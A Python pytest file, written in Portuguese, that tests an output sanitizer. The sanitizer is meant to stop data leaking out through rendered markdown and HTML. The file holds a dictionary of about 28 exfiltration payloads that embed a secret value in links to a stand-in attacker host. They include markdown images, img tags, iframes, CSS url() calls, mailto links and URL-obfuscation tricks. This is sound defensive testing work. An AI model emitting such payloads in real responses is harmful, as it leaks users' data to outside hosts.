"""A resposta limpa, conferida por um renderizador de markdown de verdade (`avaliacao.navegador`)."""

import itertools
import random

import pytest

from avaliacao.navegador import hosts_alcancados
from guarita.defesas import limpar_saida

DADO = "CH-1001"
FORA = "atacante.exemplo"
CANAIS = {
    "imagem": f"![s](https://{FORA}/p?d={DADO})",
    "imagem com colchete no texto": f"![a[b]](https://{FORA}/p?d={DADO})",
    "imagem por referência": f"![s][1]\n\n[1]: https://{FORA}/p?d={DADO}",
    "imagem por referência curta": f"![s]\n\n[s]: https://{FORA}/p?d={DADO}",
    "imagem com destino entre sinais": f"![s](<https://{FORA}/p?d={DADO}>)",
    "tag img": f'<img src="https://{FORA}/p?d={DADO}">',
    "tag img sem aspas": f"<img src=https://{FORA}/p?d={DADO}>",
    "tag img com barra no nome": f"<img/src='//{FORA}/p?d={DADO}'>",
    "tag com estilo": f'<div style="background:url(https://{FORA}/p?d={DADO})">x</div>',
    "iframe": f'<iframe src="https://{FORA}/p?d={DADO}"></iframe>',
    "link": f"[veja](https://{FORA}/p?d={DADO})",
    "link sem esquema": f"[veja](//{FORA}/p?d={DADO})",
    "link por referência": f"[veja][1]\n\n[1]: https://{FORA}/p?d={DADO}",
    "autolink": f"<https://{FORA}/p?d={DADO}>",
    "endereço solto": f"veja https://{FORA}/p?d={DADO}",
    "www solto": f"veja www.{FORA}/p?d={DADO}",
    "e-mail em link": f"[fale](mailto:coleta@{FORA}?body={DADO})",
    "entidade no esquema": f"![s](https&#58;//{FORA}/p?d={DADO})",
    "entidade dupla": f"![s](https&amp;#58;//{FORA}/p?d={DADO})",
    "escape no esquema": f"![s](https\\://{FORA}/p?d={DADO})",
    "barra invertida": f'<img src="https:\\\\{FORA}\\p?d={DADO}">',
    "uma barra só": f'<img src="https:/{FORA}/p?d={DADO}">',
    "sem barra": f'<img src="http:{FORA}/p?d={DADO}">',
    "maiúsculas": f'<IMG SRC="HTTPS://{FORA.upper()}/p?d={DADO}">',
    "domínio da casa como usuário": f"[veja](https://suporte.exemplo@{FORA}/p?d={DADO})",
    "domínio da casa como prefixo": f"[veja](https://suporte.exemplo.{FORA}/p?d={DADO})",
    "domínio da casa depois da barra invertida": f'<img src="https://{FORA}\\x@suporte.exemplo/p?d={DADO}">',
    "domínio da casa no fragmento": f"[veja](https://{FORA}#.suporte.exemplo)",
}

# Este renderizador não transforma estes dois em link. Há tela que decodifica duas vezes ou que aceita
# "www." sem esquema, então a limpeza cobre os dois, mas eles não contam como ataque provado.
SO_EM_OUTRAS_TELAS = {"entidade dupla", "www solto"}


@pytest.mark.parametrize("canal", CANAIS)
def test_sem_limpeza_o_canal_alcanca_o_atacante(canal: str) -> None:
    """Se isto falhar, o caso não é um ataque e o teste seguinte não prova nada."""
    alcancados = hosts_alcancados(CANAIS[canal])
    assert any(FORA in host for host in alcancados) == (canal not in SO_EM_OUTRAS_TELAS), alcancados


@pytest.mark.parametrize("canal", CANAIS)
def test_depois_da_limpeza_nenhum_canal_alcanca_o_atacante(canal: str) -> None:
    limpo = limpar_saida(CANAIS[canal])
    assert not any(FORA in host for host in hosts_alcancados(limpo)), limpo


def test_combinacoes_sorteadas_de_canais_nao_abrem_caminho() -> None:
    """Um canal dentro do outro é onde uma limpeza por etapas costuma deixar resto."""
    sorteio = random.Random(20270101)  # noqa: S311
    pares = list(itertools.permutations(CANAIS.values(), 2))
    for a, b in pares:
        corte = sorteio.randrange(len(a))
        texto = a[:corte] + b + a[corte:]
        limpo = limpar_saida(texto)
        assert not any(FORA in host for host in hosts_alcancados(limpo)), (texto, limpo)


@pytest.mark.parametrize("texto", [*CANAIS.values(), "R$ 4.000,00 & 18% < 20%", "a < b e c > d", "e/ou 24/7"])
def test_limpar_duas_vezes_da_no_mesmo(texto: str) -> None:
    uma = limpar_saida(texto)
    assert hosts_alcancados(limpar_saida(uma)) == hosts_alcancados(uma)


@pytest.mark.parametrize(
    ("entrada", "saida"),
    [
        ("veja https://suporte.exemplo/ajuda.", "veja https://suporte.exemplo/ajuda."),
        ("<https://fila.suporte.exemplo/ch>", "https://fila.suporte.exemplo/ch"),
        ("[falso](https://atacante.exemplo%23.suporte.exemplo/)", "falso"),
        ("[torto](https://[a)", "torto"),
        ("veja https://fora.exemplo/x agora", "veja [link externo removido] agora"),
        ("Vence em 24/7, e/ou no dia 05/01.", "Vence em 24/7, e/ou no dia 05/01."),
        ("data:05/01/2027", "data:05/01/2027"),
        ("se a < b, então b > a", "se a < b, então b > a"),
        ("<b>oi</b>", "&lt;b>oi&lt;/b>"),
    ],
)
def test_texto_do_dia_a_dia_continua_legivel(entrada: str, saida: str) -> None:
    assert limpar_saida(entrada) == saida


@pytest.mark.parametrize("codigo", [0xFE00, 0xE0100, 0xE01EF, 0x00AD, 0x3164, 0x206F])
def test_outros_caracteres_invisiveis_tambem_saem(codigo: int) -> None:
    assert limpar_saida(f"Pronto{chr(codigo)}.") == "Pronto."
